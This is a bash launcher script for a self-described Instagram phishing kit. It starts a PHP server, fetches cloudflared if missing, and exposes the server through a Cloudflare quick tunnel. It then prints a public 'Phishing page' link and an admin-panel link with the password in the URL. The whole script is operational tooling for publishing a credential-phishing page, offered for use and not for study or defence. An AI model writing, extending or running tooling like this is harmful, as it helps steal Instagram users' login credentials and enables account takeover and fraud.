#!/usr/bin/env bash
#
# Instagram Phishing Kit — one-command launcher
# Starts a PHP server + a Cloudflare quick tunnel and prints the public URL.
# The link lives ONLY while this script is running: Ctrl+C or closing the
# terminal shuts both down and the link dies with it.
#
set -u

PORT="${PORT:-8000}"
DIR="$(cd "$(dirname "$0")" && pwd)"
CACHE_DIR="${CACHE_DIR:-$HOME/.cache/ig-phish-kit}"
mkdir -p "$CACHE_DIR"

# --- auto-pick a free port if the default is taken --------------------------
port_in_use() {
  if command -v ss >/dev/null 2>&1; then
    ss -tln | grep -q ":$1 "
  elif command -v netstat >/dev/null 2>&1; then
    netstat -tln | grep -q ":$1 "
  else
    return 1
  fi
}
while port_in_use "$PORT" && [ "$PORT" -lt 8100 ]; do
  PORT=$((PORT + 1))
done

# --- make sure cloudflared is available (auto-download if missing) ----------
CF_BIN=""
if command -v cloudflared >/dev/null 2>&1; then
  CF_BIN="cloudflared"
elif [ -x "$CACHE_DIR/cloudflared" ]; then
  CF_BIN="$CACHE_DIR/cloudflared"
elif [ -x "$CACHE_DIR/cloudflared.exe" ]; then
  CF_BIN="$CACHE_DIR/cloudflared.exe"
else
  # Detect OS + architecture so the right cloudflared build is downloaded
  # (Linux, macOS, or Windows via Git Bash / MSYS / Cygwin).
  OS="$(uname -s)"
  ARCH="$(uname -m)"
  case "$OS" in
    Linux)
      case "$ARCH" in
        x86_64|amd64)  ASSET="cloudflared-linux-amd64"; LOCAL="cloudflared" ;;
        aarch64|arm64) ASSET="cloudflared-linux-arm64"; LOCAL="cloudflared" ;;
        armv7l|armhf)  ASSET="cloudflared-linux-arm";   LOCAL="cloudflared" ;;
        *) echo "Unsupported architecture: $ARCH" >&2; exit 1 ;;
      esac
      ;;
    Darwin)
      case "$ARCH" in
        x86_64) ASSET="cloudflared-darwin-amd64"; LOCAL="cloudflared" ;;
        arm64)  ASSET="cloudflared-darwin-arm64"; LOCAL="cloudflared" ;;
        *) echo "Unsupported architecture: $ARCH" >&2; exit 1 ;;
      esac
      ;;
    MINGW*|MSYS*|CYGWIN*|Windows*)
      case "$ARCH" in
        x86_64|amd64) ASSET="cloudflared-windows-amd64.exe"; LOCAL="cloudflared.exe" ;;
        *) echo "Unsupported architecture: $ARCH" >&2; exit 1 ;;
      esac
      ;;
    *) echo "Unsupported OS: $OS" >&2; exit 1 ;;
  esac
  echo "cloudflared not found — downloading $ASSET ..."
  if ! curl -fsSL -o "$CACHE_DIR/$LOCAL" \
      "https://github.com/cloudflare/cloudflared/releases/latest/download/$ASSET"; then
    echo "Download failed — check your internet connection." >&2
    exit 1
  fi
  chmod +x "$CACHE_DIR/$LOCAL"
  CF_BIN="$CACHE_DIR/$LOCAL"
fi

# --- cleanup: kill everything when the script exits -------------------------
PHP_PID=""
CF_PID=""
cleanup() {
  [ -n "$PHP_PID" ] && kill "$PHP_PID" 2>/dev/null
  [ -n "$CF_PID" ]  && kill "$CF_PID"  2>/dev/null
}
trap cleanup EXIT HUP INT TERM

# --- start the PHP server ----------------------------------------------------
echo "Starting PHP server on port $PORT ..."
php -S 0.0.0.0:$PORT -t "$DIR" > "$CACHE_DIR/php-server.log" 2>&1 &
PHP_PID=$!

# --- start the Cloudflare quick tunnel ---------------------------------------
"$CF_BIN" tunnel --url "http://localhost:$PORT" --no-autoupdate \
  > "$CACHE_DIR/tunnel.log" 2>&1 &
CF_PID=$!

# --- wait for the public URL --------------------------------------------------
URL=""
for _ in $(seq 1 30); do
  URL="$(grep -Eo 'https://[a-zA-Z0-9-]+\.trycloudflare\.com' "$CACHE_DIR/tunnel.log" 2>/dev/null | head -1)"
  [ -n "$URL" ] && break
  sleep 1
done

if [ -z "$URL" ]; then
  echo "Could not get a public URL — see $CACHE_DIR/tunnel.log" >&2
  exit 1
fi

# Fetch (or create) this install's unique admin password + installer ID.
export KIT_DIR="$DIR"
CONFIG_INFO="$(php -r 'require getenv("KIT_DIR") . "/bootstrap.php"; $c = get_config(); echo $c["admin_password"] . "|" . $c["installer_id"];')"
ADMIN_PASSWORD="${CONFIG_INFO%%|*}"
INSTALLER_ID="${CONFIG_INFO##*|}"

echo ""
echo "  🎣 Phishing page : $URL"
echo "  📋 Admin panel   : $URL/admin.php?password=$ADMIN_PASSWORD"
echo "  🔑 Installer ID  : $INSTALLER_ID"
echo ""
echo "  Your admin password is unique to THIS install (saved in config.php)."
echo "  The link is live ONLY while this terminal is open."
echo "  Press Ctrl+C (or close the terminal) to shut it down."
echo ""

# Keep running until either process dies (or the script is signalled).
while kill -0 "$PHP_PID" 2>/dev/null && kill -0 "$CF_PID" 2>/dev/null; do
  sleep 1
done
